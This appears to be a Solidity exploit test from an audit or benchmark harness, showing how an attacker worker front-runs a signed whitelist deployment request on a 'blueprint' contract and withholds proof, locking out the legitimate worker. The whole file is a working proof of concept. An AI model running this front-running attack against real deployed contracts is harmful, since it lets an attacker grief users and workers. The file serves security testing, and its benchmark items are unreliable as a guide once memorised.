// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_108_L09_r1 is ExhibitHarness {
    uint256 constant SIGNER_PK = 0xA11CE;
    address constant LEGIT_WORKER = address(0x1234567890123456789012345678901234567890);
    address constant ATTACKER_WORKER = address(0xBAD0000000000000000000000000000000000000);
    address constant RELAYER = address(0xCAFE000000000000000000000000000000000000);
    address constant USER = address(0xB0B0000000000000000000000000000000000000);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address signer = vm.addr(SIGNER_PK);
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(signer);
        nft.mint(signer, 1);

        // Baseline: legit worker can claim a normal public deployment request.
        bytes32 pid1 = keccak256("before-project");
        vm.prank(USER);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid1, "proposal-before", "server");

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        // Whitelisted user signs a createAgentWithWhitelistUsersWithSig payload.
        bytes32 pid2 = keccak256("attack-project");
        string memory prop = "proposal-attack";
        string memory url = "server";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid2, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Relayer submits the signed whitelist request.
        vm.prank(RELAYER);
        bytes32 req2 = blueprint.createAgentWithWhitelistUsersWithSig(pid2, prop, address(0), url, 1, sig);

        // Attacker worker claims the request and withholds proof.
        vm.prank(ATTACKER_WORKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Legit worker can no longer claim the request.
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "operation still works");
    }
}
